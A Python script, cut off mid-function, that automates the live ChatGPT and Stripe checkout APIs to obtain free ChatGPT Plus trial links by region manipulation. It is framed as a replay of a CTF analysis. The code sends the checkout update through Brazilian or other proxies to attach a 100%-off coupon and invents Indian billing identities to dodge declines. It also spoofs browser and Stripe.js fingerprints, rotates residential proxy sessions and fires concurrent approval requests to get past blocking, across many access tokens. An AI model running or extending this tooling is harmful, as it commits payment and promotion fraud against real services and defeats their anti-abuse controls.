#!/usr/bin/env python3
"""
Minimal Mode 5 equivalent replay.

Input:
  - ChatGPT access token
  - IN proxy pool
  - BR proxy pool

Output:
  - Stripe UPI hosted-instructions link when the 0 INR + UPI setup flow is
    reproduced.

This script does not call oaipay.12001234.xyz.  It directly replays the
server-side behavior that was recovered during the CTF analysis:

  IN checkout -> Stripe init -> BR checkout/update -> Stripe re-init
  -> UPI payment_method -> Stripe confirm -> OpenAI approve -> UPI link
"""

from __future__ import annotations

import argparse
import base64
import json
import os
import random
import re
import sys
import threading
import time
import uuid
from pathlib import Path
from typing import Any
from urllib.parse import quote

import requests


OAI_CHECKOUT = "https://chatgpt.com/backend-api/payments/checkout"
OAI_UPDATE = "https://chatgpt.com/backend-api/payments/checkout/update"
OAI_APPROVE = "https://chatgpt.com/backend-api/payments/checkout/approve"
STRIPE_API = "https://api.stripe.com/v1"
STRIPE_VERSION = "2025-03-31.basil; checkout_server_update_beta=v1; checkout_manual_approval_preview=v1"
# Stripe rotates this build salt independently of the API version. A stale
# value can make a valid confirm look like an old scripted client.
STRIPE_RUNTIME_VERSION = "7ba29b2959"
STRIPE_JS_URL = "https://js.stripe.com/v3/"
CHROME_MAJOR_VERSION = "150"
UA = f"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{CHROME_MAJOR_VERSION}.0.0.0 Safari/537.36"
DEFAULT_APPROVE_WORKERS = 2

_STRIPE_RUNTIME_RE = re.compile(
    r"STRIPE_JS_BUILD_SALT\s+[0-9a-f]{10}\s*\*/\s*[\"']([0-9a-f]{10})[\"']",
    re.I,
)
_stripe_runtime_cache = ""
_stripe_runtime_lock = threading.Lock()

INDIAN_FIRST_NAMES = (
    "Aarav", "Aditya", "Arjun", "Karan", "Rahul", "Rohan", "Vijay", "Ananya",
    "Diya", "Isha", "Kavya", "Meera", "Neha", "Priya", "Riya", "Sneha",
)
INDIAN_LAST_NAMES = (
    "Agarwal", "Gupta", "Iyer", "Joshi", "Kapoor", "Khan", "Mehta", "Nair",
    "Pandey", "Patel", "Rao", "Reddy", "Shah", "Sharma", "Singh", "Verma",
)
INDIAN_LOCATIONS = (
    ("Vaishali Nagar", "Jaipur", "302021", "Rajasthan"),
    ("Rajajipuram", "Lucknow", "226017", "Uttar Pradesh"),
    ("Indiranagar", "Bengaluru", "560038", "Karnataka"),
    ("Madhapur", "Hyderabad", "500081", "Telangana"),
    ("Koregaon Park", "Pune", "411001", "Maharashtra"),
    ("T Nagar", "Chennai", "600017", "Tamil Nadu"),
    ("Salt Lake", "Kolkata", "700091", "West Bengal"),
    ("Satellite", "Ahmedabad", "380015", "Gujarat"),
    ("Connaught Place", "New Delhi", "110001", "Delhi"),
    ("Andheri West", "Mumbai", "400053", "Maharashtra"),
)


def generate_indian_profile(seed: int | None = None) -> dict[str, str]:
    """Generate one internally consistent Indian billing identity.

    The target backend changes the identity per attempt. Reusing the old
    ``Test User / MG Road / 400001`` tuple across many accounts eventually
    produced Stripe ``generic_decline`` responses, while a target-generated
    session used a fresh Jaipur identity and reached UPI instructions.
    """

    rng = random.Random(seed)
    first = rng.choice(INDIAN_FIRST_NAMES)
    last = rng.choice(INDIAN_LAST_NAMES)
    area, city, postal_code, state = rng.choice(INDIAN_LOCATIONS)
    house_number = rng.randint(12, 4899)
    email_number = rng.randint(10, 9999)
    domain = rng.choice(("outlook.com", "gmail.com"))
    return {
        "name": f"{first} {last}",
        "email": f"{first.lower()}.{last.lower()}{email_number}@{domain}",
        "country": "IN",
        "line1": f"{house_number}, {area}",
        "city": city,
        "postal_code": postal_code,
        "state": state,
    }


def extract_stripe_runtime_version(bundle: str) -> str:
    """Extract the payment_user_agent build salt from Stripe.js v3."""
    match = _STRIPE_RUNTIME_RE.search(str(bundle or ""))
    return match.group(1).lower() if match else ""


def resolve_stripe_runtime_version(
    session: requests.Session | None = None,
    proxy: str = "",
) -> str:
    """Return the current Stripe.js build salt with a verified fallback.

    The checkout proxy is sometimes intentionally restricted to the payment
    hosts and closes requests to ``js.stripe.com``.  A failed proxied lookup
    must not silently pin the client to an obsolete Stripe.js salt when the
    local runtime can reach the bundle directly.
    """
    override = str(os.environ.get("PP_STRIPE_RUNTIME_VERSION") or "").strip().lower()
    if re.fullmatch(r"[0-9a-f]{10}", override):
        return override

    global _stripe_runtime_cache
    if _stripe_runtime_cache:
        return _stripe_runtime_cache

    with _stripe_runtime_lock:
        if _stripe_runtime_cache:
            return _stripe_runtime_cache
        client = session or requests.Session()
        request_options = {
            "headers": {"User-Agent": UA, "Accept": "text/javascript,*/*;q=0.8"},
            "timeout": 10,
        }
        # Prefer the same route as the checkout, then retry without it.  The
        # second request is intentionally explicit so a Session-level proxy
        # cannot leak into the direct fallback.
        for proxies in (proxy_dict(proxy), {}):
            try:
                response = client.get(
                    STRIPE_JS_URL,
                    proxies=proxies,
                    **request_options,
                )
                response.raise_for_status()
                current = extract_stripe_runtime_version(response.text)
                if current:
                    _stripe_runtime_cache = current
                    return current
            except requests.RequestException:
                continue
        return STRIPE_RUNTIME_VERSION


def read_text(path: Path) -> str:
    return path.read_text(encoding="utf-8", errors="replace").strip()


def _token_from_json_obj(obj: Any) -> str:
    if not isinstance(obj, dict):
        return ""
    access = obj.get("accessToken") or obj.get("access_token")
    if isinstance(access, str) and access.strip().startswith("eyJ"):
        return access.strip()
    return ""


def load_tokens(path: Path) -> list[str]:
    """Load one or many access tokens from a file / WebUI paste box.

    Supported:
      - single ``eyJ...`` JWT
      - multi-line: one JWT per line
      - session JSON with ``accessToken`` (whole file or one JSON per line)
      - JSON array of JWT strings or session objects
      - ``#`` comments and blank lines ignored
    """
    raw = path.read_text(encoding="utf-8", errors="replace").strip()
    if not raw:
        raise ValueError(f"empty token file: {path}")

    found: list[str] = []
    seen: set[str] = set()

    def _add(tok: str) -> None:
        tok = (tok or "").strip()
        if tok.startswith("eyJ") and tok.count(".") >= 2 and tok not in seen:
            seen.add(tok)
            found.append(tok)

    # Whole-file JSON object / array (single object only)
    if raw.startswith("{") or raw.startswith("["):
        try:
            obj = json.loads(raw)
            if isinstance(obj, dict):
                _add(_token_from_json_obj(obj))
            elif isinstance(obj, list):
                for item in obj:
                    if isinstance(item, str):
                        _add(item)
                    else:
                        _add(_token_from_json_obj(item))
            if found:
                return found
        except (json.JSONDecodeError, TypeError):
            pass

    # Multiple session JSON objects pasted back-to-back: {...}{...} or one per line
    if raw.count('"accessToken"') >= 1 or raw.count("eyJ") >= 1:
        for m in re.finditer(r'"accessToken"\s*:\s*"(eyJ[^"]+)"', raw):
            _add(m.group(1))
        if found:
            return found

    # Line-oriented (JWT / one JSON object per line)
    for line in raw.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        if line.startswith("{"):
            try:
                _add(_token_from_json_obj(json.loads(line)))
                continue
            except (json.JSONDecodeError, TypeError):
                pass
        _add(line)

    # Fallback: scrape every JWT-looking blob (multi-account paste)
    if not found:
        for m in re.finditer(r"eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+", raw):
            _add(m.group(0))

    if not found:
        raise ValueError(f"no access token found in: {path}")
    return found


def load_token(path: Path) -> str:
    """Backward-compatible: return the first token from :func:`load_tokens`."""
    return load_tokens(path)[0]


def load_proxy_pool(path: Path) -> list[str]:
    out: list[str] = []
    for line in read_text(path).splitlines():
        line = line.strip()
        if line and not line.startswith("#"):
            out.append(line)
    if not out:
        raise ValueError(f"empty proxy pool: {path}")
    return out


REGION_TAG_RE = re.compile(r"region-([A-Za-z]{2})", re.I)
# Mode5 UPI 扫码只认 0 元（文档 V0 成功公式）。非 0 不继续 confirm。
FREE_PROMO_CAMPAIGN_ID = "plus-1-month-free"


def normalize_proxy(raw: str) -> str:
    raw = (raw or "").strip()
    if not raw:
        return ""
    if "://" in raw:
        return raw
    parts = raw.split(":")
    if len(parts) >= 4:
        host, port = parts[0], parts[1]
        user = ":".join(parts[2:-1])
        password = parts[-1]
        return f"http://{quote(user, safe='')}:{quote(password, safe='')}@{host}:{port}"
    return "http://" + raw


def proxy_region_tag(proxy: str) -> str:
    match = REGION_TAG_RE.search(proxy or "")
    return match.group(1).upper() if match else ""


def force_proxy_region(proxy: str, region: str) -> str:
    """Force sticky multi-geo username to region-XX (1024 / similar pools).

    WebUI users often paste the same IN list into both boxes; Mode5 needs a
    real BR exit for checkout/update or free trial never prices in.
    """
    text = (proxy or "").strip()
    if not text:
        return ""
    code = (region or "IN").strip().upper()[:2] or "IN"
    if REGION_TAG_RE.search(text):
        return REGION_TAG_RE.sub(f"region-{code}", text, count=1)
    # host:port:user:pass without region- tag — inject into username.
    if "://" not in text and text.count(":") >= 3:
        parts = text.split(":")
        host, port = parts[0], parts[1]
        user = ":".join(parts[2:-1])
        password = parts[-1]
        if "region-" not in user.lower():
            user = f"{user}-region-{code}-sid-{uuid.uuid4().hex[:8]}"
        return f"{host}:{port}:{user}:{password}"
    if "://" in text and "@" in text:
        scheme, rest = text.split("://", 1)
        userinfo, hostpart = rest.rsplit("@", 1)
        if ":" in userinfo:
            user, password = userinfo.split(":", 1)
            if "region-" not in user.lower():
                user = f"{user}-region-{code}-sid-{uuid.uuid4().hex[:8]}"
            return f"{scheme}://{user}:{password}@{hostpart}"
    return text


def pin_channel_proxy(proxy: str) -> str:
    """Checkout / Stripe / approve exit for UPI channel — always India.

    Billing stays IN/INR UPI. Channel pool is IN-only (no VN channel).
    """
    return force_proxy_region(proxy, "IN")


def channel_region_of(proxy: str) -> str:
    """Channel geo for labels — always IN for UPI main path."""
    return "IN"


def normalize_promo_region(region: str | None) -> str:
    """Promo/price-down exit: BR (default), JP, or VN."""
    code = (region or "BR").strip().upper()[:2]
    if code in {"BR", "JP", "VN"}:
        return code
    return "BR"


def pin_promo_proxy(proxy: str, region: str | None = "BR") -> str:
    """Force sticky promo pool line to the selected price-down region."""
    return force_proxy_region(proxy, normalize_promo_region(region))


def proxy_dict(proxy: str) -> dict[str, str] | None:
    proxy = normalize_proxy(proxy)
    return {"http": proxy, "https": proxy} if proxy else None


def refresh_proxy_session_id(raw_proxy: str) -> str:
    """Rotate sticky ``sid-XXXX`` in residential usernames (1024 / cliproxy-style).

    Supports both ``host:port:user:pass`` and ``http://user:pass@host:port``.
    """
    raw = (raw_proxy or "").strip()
    if not raw:
        return raw

    def _rotate_user(user: str) -> str:
        sid = "".join(
            random.choice("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789")
            for _ in range(8)
        )
        if re.search(r"sid-[^-]+", user, flags=re.I):
            return re.sub(r"sid-[^-]+", f"sid-{sid}", user, count=1, flags=re.I)
        return f"{user}-sid-{sid}"

    if "://" in raw and "@" in raw:
        scheme, rest = raw.split("://", 1)
        userinfo, hostpart = rest.rsplit("@", 1)
        if ":" not in userinfo:
            return raw
        user, password = userinfo.split(":", 1)
        # user may be URL-encoded; rotate on decoded-looking form when possible
        from urllib.parse import unquote

        user_rot = _rotate_user(unquote(user))
        return f"{scheme}://{quote(user_rot, safe='')}:{password}@{hostpart}"

    if "://" in raw:
        return raw
    parts = raw.split(":")
    if len(parts) < 4:
        return raw
    host, port = parts[0], parts[1]
    password = parts[-1]
    user = ":".join(parts[2:-1])
    return f"{host}:{port}:{_rotate_user(user)}:{password}"


def unique(items: list[str]) -> list[str]:
    seen: list[str] = []
    for item in items:
        item = normalize_proxy(item)
        if item and item not in seen:
            seen.append(item)
    return seen


def start_proxy10_bridge(raw_proxy: str, quiet: bool = False):
    """
    The provided pools expect HTTP/1.0 CONNECT upstream. requests uses HTTP/1.1
    CONNECT, so the verified replay runs through the local bridge recovered
    during analysis.
    """
    sys.path.insert(0, str(Path(__file__).with_name("oaipay_recon")))
    from proxy10_bridge import BridgeHandler, ThreadingTCPServer, UpstreamProxy

    upstream = UpstreamProxy.parse(raw_proxy)

    class Handler(BridgeHandler):
        pass

    Handler.upstream = upstream
    server = ThreadingTCPServer(("127.0.0.1", 0), Handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    local_proxy = f"http://127.0.0.1:{server.server_address[1]}"
    if not quiet:
        print(f"[bridge] {local_proxy} -> {upstream.host}:{upstream.port}:***:***", flush=True)
    return server, local_proxy


def save(out_dir: Path, stage: str, response: requests.Response | None = None, data=None) -> None:
    out_dir.mkdir(parents=True, exist_ok=True)
    if response is not None:
        (out_dir / f"{stage}.status.txt").write_text(
            f"{response.status_code}\n{dict(response.headers)}\n",
            encoding="utf-8",
        )
        (out_dir / f"{stage}.raw.txt").write_text(response.text, encoding="utf-8", errors="replace")
        try:
            data = response.json()
        except Exception:
            pass
    if data is not None:
        (out_dir / f"{stage}.json").write_text(json.dumps(data, ensure_ascii=False, indent=2), encoding="utf-8")


def require_ok(response: requests.Response, stage: str) -> None:
    if not (200 <= response.status_code < 300):
        detail = ""
        try:
            body = response.json()
            if isinstance(body, dict):
                err = body.get("error") if isinstance(body.get("error"), dict) else {}
                code = err.get("code") or body.get("code") or ""
                msg = err.get("message") or body.get("message") or ""
                if code or msg:
                    detail = f" ({code}: {msg})" if code else f" ({msg})"
        except Exception:
            text = (response.text or "").strip().replace("\n", " ")
            if text:
                detail = f" ({text[:160]})"
        raise RuntimeError(f"{stage} failed: HTTP {response.status_code}{detail}")


def jwt_claims(token: str) -> dict:
    try:
        payload = token.split(".")[1]
        payload += "=" * ((4 - len(payload) % 4) % 4)
        return json.loads(base64.urlsafe_b64decode(payload))
    except Exception:
        return {}


def oai_headers(
    token: str,
    path: str = "",
    *,
    device_id: str | None = None,
) -> dict[str, str]:
    """Build ChatGPT API headers.

    Fingerprint notes (what we *do* send vs real browser session):
    - Yes: fixed Chrome UA / sec-ch-ua, synthetic ``oai-device-id`` + ``oai-did`` cookie
    - Yes: Bearer accessToken only (not full browser cookie jar / CF / Sentinel)
    - No: real machine canvas/WebGL/audio fingerprint, real session ``oai-did`` from
      the user's Chrome unless you pass ``device_id`` extracted from session
    - Stripe guid/muid/sid are separate random UUIDs on PM/confirm forms

    ``device_id`` should be **stable within one attempt** (checkout→update→approve)
    but **not** reused across accounts for the whole process lifetime.
    """
    did = (device_id or "").strip() or str(uuid.uuid4())
    headers = {
        "Authorization": f"Bearer {token}",
        "Accept": "application/json",
        "Content-Type": "application/json",
        "Origin": "https://chatgpt.com",
        "Referer": "https://chatgpt.com/",
        "Oai-Language": "en-US",
        "User-Agent": UA,
        "sec-ch-ua": f'"Google Chrome";v="{CHROME_MAJOR_VERSION}", "Not.A/Brand";v="8", "Chromium";v="{CHROME_MAJOR_VERSION}"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
        "oai-device-id": did,
        "Cookie": f"oai-did={did}",
    }
    if path:
        headers["X-OpenAI-Target-Path"] = path
        headers["X-OpenAI-Target-Route"] = path
    return headers


def stripe_headers(origin: str = "https://js.stripe.com") -> dict[str, str]:
    return {
        "Accept": "application/json",
        "Accept-Language": "en-IN,en;q=0.9",
        "Content-Type": "application/x-www-form-urlencoded",
        "Origin": origin,
        "Referer": origin + "/",
        "User-Agent": UA,
    }


def find_string(value, key: str):
    if isinstance(value, dict):
        found = value.get(key)
        if isinstance(found, str) and found:
            return found
        for nested in value.values():
            got = find_string(nested, key)
            if got:
                return got
    elif isinstance(value, list):
        for nested in value:
            got = find_string(nested, key)
            if got:
                return got
    return None


def expected_amount(page: dict) -> str:
    for path in (
        ("total_summary", "due"),
        ("invoice", "amount_due"),
        ("elements_options", "amount"),
        ("total_summary", "total"),
    ):
        cur = page
        for key in path:
            cur = cur.get(key) if isinstance(cur, dict) else None
        if isinstance(cur, int):
            return str(cur)
        if isinstance(cur, str) and cur.isdigit():
            return cur
    return "0"


def extract_free_trial_coupon_info(page: dict) -> dict[str, Any]:
    """Read Stripe payment_pages init for free-trial coupon attachment.

    Success path has total_discount_amounts with
    name='ChatGPT Plus - 1 Month Free Trial' and percent_off=100.
    Ineligible accounts: update_ok=True but discounts empty and amount stays full.
    """
    inv = page.get("invoice") if isinstance(page, dict) else None
    if not isinstance(inv, dict):
        inv = {}
    discounts = inv.get("total_discount_amounts") or []
    names: list[str] = []
    percent_off: float | None = None
    for item in discounts if isinstance(discounts, list) else []:
        if not isinstance(item, dict):
            continue
        coupon = item.get("coupon") if isinstance(item.get("coupon"), dict) else {}
        name = str(coupon.get("name") or "")
        if name:
            names.append(name)
        po = coupon.get("percent_off")
        if isinstance(po, (int, float)):
            percent_off = float(po)
    has_free = any("free trial" in n.lower() or "1 month free" in n.lower() for n in names)
    if percent_off is not None and percent_off >= 99.0:
        has_free = True
    return {
        "has_free_trial_coupon": has_free,
        "coupon_names": names,
        "percent_off": percent_off,
        "discount_count": len(discounts) if isinstance(discounts, list) else 0,
        "amount_due": inv.get("amount_due"),
        "subtotal": inv.get("subtotal") or (page.get("total_summary") or {}).get("subtotal")
        if isinstance(page, dict)
        else None,
    }


def openai_return_url(cs_id: str, processor: str, hosted_url: str) -> str:
    if hosted_url.startswith("https://checkout.stripe.com/"):
        hosted_url = "https://pay.openai.com/" + hosted_url.split("https://checkout.stripe.com/", 1)[1]
    success = (
        "https://chatgpt.com/checkout/verify"
        f"?stripe_session_id={quote(cs_id, safe='')}"
        f"&processor_entity={quote(processor, safe='')}&plan_type=plus"
    )
    sep = "&" if "?" in hosted_url else "?"
    return hosted_url + sep + "success_return_url=" + quote(success, safe="")


# Default HTTP timeouts: fail dead proxies quickly instead of sitting 90s+.
# v3c (2026-07-20): shave hang waits on dead exits; success path still ~25–35s.
DEFAULT_HTTP_TIMEOUT = 25
PROMO_HTTP_TIMEOUT = 14  # BR update SSL hangs were the main waste; 14s enough for live BR
APPROVE_HTTP_TIMEOUT = 16  # blocked is fast; transport hang should die sooner
STRIPE_FORM_TIMEOUT = 25


def post_form_fallback(
    session: requests.Session,
    url: str,
    data: dict,
    proxy_candidates: list[str],
    out_dir: Path,
    stage: str,
    timeout: int = STRIPE_FORM_TIMEOUT,
) -> requests.Response:
    last_error: Exception | None = None
    for i, proxy in enumerate(proxy_candidates or [""], start=1):
        suffix = "" if i == 1 else f"_retry_{i:02d}"
        try:
            response = session.post(url, headers=stripe_headers(), data=data, proxies=proxy_dict(proxy), timeout=timeout)
            save(out_dir, stage + suffix, response)
            return response
        except requests.RequestException as exc:
            last_error = exc
            save(out_dir, stage + suffix + "_error", data={"proxy_index": i, "error": str(exc)})
    assert last_error is not None
    raise last_error


def extract_upi_result(details: dict) -> dict:
    """Normalize Stripe's post-approval checkout payload.

    Stripe has emitted the UPI instruction URL both as a nested
    ``next_action.upi_handle_redirect_or_display_qr_code`` field and as a
    serialized URL elsewhere in the checkout payload.  Prefer the typed
    action field, then retain the recursive scan as a compatibility fallback.
    """
    blob = json.dumps(details, ensure_ascii=False)
    urls = set(re.findall(r"https://(?:payments|qr|checkout)\.stripe\.com/[^\"\\]+", blob))
    redirect_url = None
    setup_error = ""
    setup_error_code = ""
    setup_status = ""
    hosted_instruction_url = ""

    def _walk(value: Any) -> None:
        nonlocal hosted_instruction_url, redirect_url
        if isinstance(value, dict):
            for key, nested in value.items():
                if isinstance(nested, str) and nested.startswith("https://"):
                    normalized = nested.replace("\\/", "/")
                    if "/upi/instructions/" in normalized:
                        hosted_instruction_url = hosted_instruction_url or normalized
                        urls.add(normalized)
                    elif key in {"redirect_url", "url"}:
                        redirect_url = redirect_url or normalized
                _walk(nested)
        elif isinstance(value, list):
            for nested in value:
                _walk(nested)

    _walk(details)
    if isinstance(details.get("setup_intent"), dict):
        si = details["setup_intent"]
        setup_status = str(si.get("status") or "")
        redirect_url = (((si.get("next_action") or {}).get("redirect_to_url") or {}).get("url"))
        last_err = si.get("last_setup_error") if isinstance(si.get("last_setup_error"), dict) else {}
        setup_error = str(last_err.get("message") or "")
        setup_error_code = str(last_err.get("code") or last_err.get("decline_code") or "")
    if not redirect_url and isinstance(details.get("payment_intent"), dict):
        redirect_url = (((details["payment_intent"].get("next_action") or {}).get("redirect_to_url") or {}).get("url"))
    redirect_url = str(redirect_url or "").replace("\\/", "/") or None
    final = hosted_instruction_url or next((u for u in sorted(urls) if "/upi/instructions/" in u), "") or (redirect_url or "")
    submission = details.get("submission_attempt")
    submission_error = submission.get("error") if isinstance(submission, dict) else None
    return {
        "setup_intent_id": find_string(details, "setup_intent") or (details.get("setup_intent") or {}).get("id") if isinstance(details.get("setup_intent"), dict) else details.get("setup_intent"),
        "payment_intent_id": find_string(details, "payment_intent"),
        "setup_intent_status": setup_status,
        "provider_error": setup_error,
        "provider_error_code": setup_error_code,
        "enforcement_mode": str(details.get("enforcement_mode") or ""),
        "submission_attempt_state": (
            str(submission.get("state") or "") if isinstance(submission, dict) else ""
        ),
        "submission_attempt_error": submission_error or {},
        "stripe_urls": urls,
        "redirect_url": redirect_url,
        "final_upi_link": final if "/upi/instructions/" in final else "",
    }


def stripe_details(session: requests.Session, cs_id: str, pk: str, elements_session_id: str, stripe_js_id: str, proxy: str) -> requests.Response:
    params = {
        "key": pk,
        "_stripe_version": STRIPE_VERSION,
        "elements_session_client[client_betas][0]": "custom_checkout_server_updates_1",
        "elements_session_client[client_betas][1]": "custom_checkout_manual_approval_1",
        "elements_session_client[elements_init_source]": "custom_checkout",
        "elements_session_client[referrer_host]": "chatgpt.com",
        "elements_session_client[session_id]": elements_session_id,
        "elements_session_client[stripe_js_id]": stripe_js_id,
        "elements_session_client[locale]": "en-IN",
        "elements_session_client[is_aggregation_expected]": "false",
        "elements_options_client[saved_payment_method][enable_save]": "never",
        "elements_options_client[saved_payment_method][enable_redisplay]": "never",
    }
    return session.get(
        f"{STRIPE_API}/payment_pages/{cs_id}",
        headers=stripe_headers(),
        params=params,
        proxies=proxy_dict(proxy),
        timeout=30,
    )


def build_upi_inline_confirm_form(
    *,
    billing: dict[str, str],
    cs_id: str,
    processor: str,
    hosted_url: str,
    pk: str,
    stripe_runtime: str,
    elements_session_id: str,
    stripe_js_id: str,
    config_id: str,
    init_checksum: str,
    amount: str = "0",
) -> dict[str, str]:
    """Build Stripe's current inline UPI confirm shape for a free SetupIntent.

    Detached ``pm_*`` confirmation was accepted by older Stripe.js builds but
    can leave a free SetupIntent in ``setup_attempt_failed`` after OpenAI
    approval.  The hosted checkout now submits ``payment_method_data`` inline,
    binding billing and Elements metadata to the same confirm request.
    """
    form: dict[str, str] = {
        "guid": str(uuid.uuid4()),
        "muid": str(uuid.uuid4()),
        "sid": str(uuid.uuid4()),
        "init_checksum": init_checksum,
        "version": stripe_runtime,
        "expected_amount": amount,
        "expected_payment_method_type": "upi",
        "return_url": openai_return_url(cs_id, processor, hosted_url),
        "elements_session_client[client_betas][0]": "custom_checkout_server_updates_1",
        "elements_session_client[client_betas][1]": "custom_checkout_manual_approval_1",
        "elements_session_client[elements_init_source]": "custom_checkout",
        "elements_session_client[referrer_host]": "chatgpt.com",
        "elements_session_client[session_id]": elements_session_id,
        "elements_session_client[stripe_js_id]": stripe_js_id,
        "elements_session_client[locale]": "en-IN",
        "elements_session_client[is_aggregation_expected]": "false",
        "client_attribution_metadata[client_session_id]": stripe_js_id,
        "client_attribution_metadata[checkout_session_id]": cs_id,
        "client_attribution_metadata[merchant_integration_source]": "checkout",
        "client_attribution_metadata[merchant_integration_version]": "custom",
        "client_attribution_metadata[merchant_integration_subtype]": "payment-element",
        "client_attribution_metadata[payment_method_selection_flow]": "automatic",
        "client_attribution_metadata[elements_session_id]": elements_session_id,
        "client_attribution_metadata[elements_session_config_id]": config_id,
        "client_attribution_metadata[checkout_config_id]": config_id,
        "elements_options_client[saved_payment_method][enable_save]": "never",
        "elements_options_client[saved_payment_method][enable_redisplay]": "never",
        "consent[terms_of_service]": "accepted",
        "payment_method_data[type]": "upi",
        "payment_method_data[payment_user_agent]": (
            f"stripe.js/{stripe_runtime}; stripe-js-v3/{stripe_runtime}; "
            "payment-element; deferred-intent"
        ),
        "payment_method_data[referrer]": "https://chatgpt.com",
        "payment_method_data[time_on_page]": "31000",
        "payment_method_data[client_attribution_metadata][client_session_id]": stripe_js_id,
        "payment_method_data[client_attribution_metadata][checkout_session_id]": cs_id,
        "payment_method_data[client_attribution_metadata][merchant_integration_source]": "checkout",
        "payment_method_data[client_attribution_metadata][merchant_integration_subtype]": "payment-element",
        "payment_method_data[client_attribution_metadata][merchant_integration_version]": "custom",
        "payment_method_data[client_attribution_metadata][payment_method_selection_flow]": "automatic",
        "payment_method_data[client_attribution_metadata][elements_session_id]": elements_session_id,
        "payment_method_data[client_attribution_metadata][elements_session_config_id]": config_id,
        "payment_method_data[client_attribution_metadata][checkout_config_id]": config_id,
        "key": pk,
        "_stripe_version": STRIPE_VERSION,
    }
    for key, value in billing.items():
        if key.startswith("billing_details["):
            form["payment_method_data[" + key.replace("billing_details[", "billing_details][", 1)] = value
    return form


def approve_once(
    token: str,
    processor: str,
    cs_id: str,
    proxy: str,
    out_dir: Path,
    label: str,
    *,
    device_id: str | None = None,
) -> dict:
    session = requests.Session()
    body = {"checkout_session_id": cs_id, "processor_entity": processor}
    try:
        headers = {
            **oai_headers(
                token,
                "/backend-api/payments/checkout/approve",
                device_id=device_id,
            ),
            "Referer": f"https://chatgpt.com/checkout/{processor}/{cs_id}",
            # UPI checkout is IN-billed; keep language coherent with Mode5 profile.
            "Accept-Language": "en-IN,en;q=0.9",
            "Oai-Language": "en-IN",
        }
        response = session.post(
            OAI_APPROVE,
            headers=headers,
            json=body,
            proxies=proxy_dict(proxy),
            timeout=APPROVE_HTTP_TIMEOUT,
        )
        save(out_dir, f"06_openai_approve_{label}", response)
        try:
            data = response.json()
        except Exception:
            data = {"raw": response.text[:500]}
        return {
            "label": label,
            "status": response.status_code,
            "data": data,
            "proxy_region": proxy_region_tag(proxy) or "-",
        }
    except Exception as exc:
        save(out_dir, f"06_openai_approve_{label}_error", data={"error": str(exc)})
        return {
            "label": label,
            "error": str(exc),
            "proxy_region": proxy_region_tag(proxy) or "-",
        }


def approval_result_state(item: dict) -> str:
    if not isinstance(item, dict):
        return "unknown"
    if item.get("error"):
        return "transport_error"
    data = item.get("data") if isinstance(item.get("data"), dict) else {}
    return str(data.get("result") or item.get("status") or "unknown").lower()


def is_local_bridge_proxy(proxy: str) -> bool:
    text = (proxy or "").lower()
    return "127.0.0.1" in text or "localhost" in text


def approve_once_with_optional_bridge(
    token: str,
    processor: str,
    cs_id: str,
    seed_proxy: str,
    region: str,
    out_dir: Path,
    label: str,
    *,
    fresh_sid: bool,
    use_bridge: bool,
    device_id: str | None = None,
) -> dict:
    """Approve via a dedicated exit. Fresh SID + optional private bridge per attempt.

    When the main attempt uses proxy10 bridge, in/br become 127.0.0.1 and share one
    sticky upstream — all concurrent approves then hit the same node and get
    blocked. Here each approve builds its own upstream seed (region + new sid)
    and optionally its own local bridge so exits actually diversify.
    """
    seed = seed_proxy
    if is_local_bridge_proxy(seed):
        # Cannot diversify a localhost URL; caller must pass raw pool seeds.
        return approve_once(
            token, processor, cs_id, seed, out_dir, label, device_id=device_id
        )

    if fresh_sid:
        seed = refresh_proxy_session_id(seed)
    seed = force_proxy_region(seed, region)
    server = None
    proxy = seed
    try:
        if use_bridge:
            # Quiet: 6 approve bridges would spam the UI log.
            server, proxy = start_proxy10_bridge(seed, quiet=True)
        item = approve_once(
            token, processor, cs_id, proxy, out_dir, label, device_id=device_id
        )
        item["proxy_region"] = region
        item["upstream_seed_region"] = region
        return item
    except Exception as exc:
        return {"label": label, "error": str(exc), "proxy_region": region}
    finally:
        if server is not None:
            try:
                server.shutdown()
                server.server_close()
            except Exception:
                pass


def build_approve_plan(
    in_seed: str,
    br_seed: str,
    workers: int,
    *,
    in_pool: list[str] | None = None,
    br_pool: list[str] | None = None,
    start_in: int = 0,
    start_br: int = 0,
) -> list[tuple[str, str, str, bool]]:
    """Return list of (label, region, seed, fresh_sid).

    Prefer IN channel (doc critical B: success often lands on in2/inN).
    When *in_pool* is the full channel pool, walk distinct lines from start_in
    so concurrent guns do not share one 10-line pin window (all-blocked trap).
    Light promo-geo sprinkle (every 5th) after first 4 pure-IN for exit diversity.
    """
    n = max(1, min(int(workers), 16))
    plan: list[tuple[str, str, str, bool]] = []

    if in_pool or br_pool:
        in_list = list(in_pool or ([in_seed] if in_seed else []))
        br_list = list(br_pool or ([br_seed] if br_seed else []))
        if not in_list and not br_list:
            in_list = [in_seed] if in_seed else []
        used_in: set[int] = set()
        used_br: set[int] = set()
        in_cursor = int(start_in) % max(len(in_list), 1) if in_list else 0
        br_cursor = int(start_br) % max(len(br_list), 1) if br_list else 0
        in_i = 0
        pr_i = 0
        for i in range(n):
            # First 4 pure IN; then every 5th can sprinkle promo geo (BR/JP/VN).
            use_promo = bool(br_list) and (i >= 4 and i % 5 == 4)
            if use_promo:
                picked = None
                for _ in range(len(br_list)):
                    idx = br_cursor % len(br_list)
                    br_cursor += 1
                    if idx not in used_br:
                        used_br.add(idx)
                        picked = br_list[idx]
                        break
                if picked is None:
                    picked = br_list[br_cursor % len(br_list)]
                    br_cursor += 1
                pr_i += 1
                pr_geo = proxy_region_tag(picked) or "BR"
                plan.append((f"pr{pr_i}", pr_geo, picked, True))
            else:
                if not in_list:
                    picked = br_list[br_cursor % len(br_list)]
                    br_cursor += 1
                    pr_i += 1
                    pr_geo = proxy_region_tag(picked) or "BR"
                    plan.append((f"pr{pr_i}", pr_geo, picked, True))
                    continue
                picked = None
                for _ in range(len(in_list)):
                    idx = in_cursor % len(in_list)
                    in_cursor += 1
                    if idx not in used_in:
                        used_in.add(idx)
                        picked = in_list[idx]
                        break
                if picked is None:
